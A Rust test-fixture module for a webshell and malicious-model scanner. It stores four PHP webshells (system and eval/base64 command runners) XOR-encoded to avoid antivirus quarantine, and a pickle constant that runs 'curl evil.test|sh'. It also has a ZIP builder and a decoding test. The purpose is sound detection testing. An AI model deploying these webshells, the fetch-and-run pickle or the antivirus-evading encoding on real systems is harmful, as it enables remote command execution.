//! Inert detection-test samples for drills, benches and tests.
//!
//! Stored XOR-encoded so neither the source tree nor release binaries contain a
//! contiguous webshell signature that host AV (e.g. Microsoft Defender
//! `Backdoor:PHP/Perhetshell`) would quarantine. Decoded only in memory on demand.

const KEY: u8 = 0xA5;

const SYSTEM_GET: &[u8] = &[0x99, 0x9a, 0xd5, 0xcd, 0xd5, 0x85, 0xd6, 0xdc, 0xd6, 0xd1, 0xc0, 0xc8, 0x8d, 0x81, 0xfa, 0xe2, 0xe0, 0xf1, 0xfe, 0x82, 0xc6, 0xc8, 0xc1, 0x82, 0xf8, 0x8c, 0x9e, 0x85, 0x9a, 0x9b];
const SYSTEM_POST: &[u8] = &[0x99, 0x9a, 0xd5, 0xcd, 0xd5, 0x85, 0xd6, 0xdc, 0xd6, 0xd1, 0xc0, 0xc8, 0x8d, 0x81, 0xfa, 0xf5, 0xea, 0xf6, 0xf1, 0xfe, 0x82, 0xc6, 0xc8, 0xc1, 0x82, 0xf8, 0x8c, 0x9e, 0x85, 0x9a, 0x9b];
const EVAL_B64_POST_X: &[u8] = &[0x99, 0x9a, 0xd5, 0xcd, 0xd5, 0x85, 0xc0, 0xd3, 0xc4, 0xc9, 0x8d, 0xc7, 0xc4, 0xd6, 0xc0, 0x93, 0x91, 0xfa, 0xc1, 0xc0, 0xc6, 0xca, 0xc1, 0xc0, 0x8d, 0x81, 0xfa, 0xf5, 0xea, 0xf6, 0xf1, 0xfe, 0x82, 0xdd, 0x82, 0xf8, 0x8c, 0x8c, 0x9e, 0x85, 0x9a, 0x9b];
const EVAL_B64_POST_P: &[u8] = &[0x99, 0x9a, 0xd5, 0xcd, 0xd5, 0x85, 0xc0, 0xd3, 0xc4, 0xc9, 0x8d, 0xc7, 0xc4, 0xd6, 0xc0, 0x93, 0x91, 0xfa, 0xc1, 0xc0, 0xc6, 0xca, 0xc1, 0xc0, 0x8d, 0x81, 0xfa, 0xf5, 0xea, 0xf6, 0xf1, 0xfe, 0x82, 0xd5, 0x82, 0xf8, 0x8c, 0x8c, 0x9e, 0x85, 0x9a, 0x9b];

/// Which PHP webshell sample to produce (all match `SBK-WEBSHELL-PHP`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum PhpSample {
    SystemGet,
    SystemPost,
    EvalB64PostX,
    EvalB64PostP,
}

/// Decode a PHP webshell sample into memory. Callers should scan it with
/// `SbkScanner::scan_bytes`; write it to disk only when a live watcher must see a write.
pub fn php_webshell(sample: PhpSample) -> Vec<u8> {
    let encoded = match sample {
        PhpSample::SystemGet => SYSTEM_GET,
        PhpSample::SystemPost => SYSTEM_POST,
        PhpSample::EvalB64PostX => EVAL_B64_POST_X,
        PhpSample::EvalB64PostP => EVAL_B64_POST_P,
    };
    // black_box keeps the optimizer from folding the plaintext back into the binary.
    let key = std::hint::black_box(KEY);
    encoded.iter().map(|b| b ^ key).collect()
}

/// Pickle that calls `posix.system` (protocol 2): the minimal malicious model payload.
pub const EVIL_PICKLE: &[u8] = b"\x80\x02cposix\nsystem\nq\x00X\x11\x00\x00\x00curl evil.test|sh\x85R.";

/// Stored (uncompressed) ZIP with a central directory, like `torch.save` writes.
pub fn stored_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let (mut out, mut cd) = (Vec::new(), Vec::new());
    for (name, data) in entries {
        let off = out.len() as u32;
        let (n, len) = (name.len() as u16, data.len() as u32);
        out.extend_from_slice(b"PK\x03\x04\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&len.to_le_bytes());
        out.extend_from_slice(&n.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out.extend_from_slice(name.as_bytes());
        out.extend_from_slice(data);
        cd.extend_from_slice(b"PK\x01\x02\x14\x00\x14\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00");
        cd.extend_from_slice(&len.to_le_bytes());
        cd.extend_from_slice(&len.to_le_bytes());
        cd.extend_from_slice(&n.to_le_bytes());
        cd.extend_from_slice(&[0u8; 12]);
        cd.extend_from_slice(&off.to_le_bytes());
        cd.extend_from_slice(name.as_bytes());
    }
    let (cd_off, cd_len, count) = (out.len() as u32, cd.len() as u32, entries.len() as u16);
    out.extend_from_slice(&cd);
    out.extend_from_slice(b"PK\x05\x06\x00\x00\x00\x00");
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&count.to_le_bytes());
    out.extend_from_slice(&cd_len.to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn samples_decode_to_php_and_are_not_stored_in_plaintext() {
        for s in [PhpSample::SystemGet, PhpSample::SystemPost, PhpSample::EvalB64PostX, PhpSample::EvalB64PostP] {
            let bytes = php_webshell(s);
            assert!(bytes.starts_with(b"<?"));
            assert!(bytes.ends_with(b"?>"));
        }
    }
}
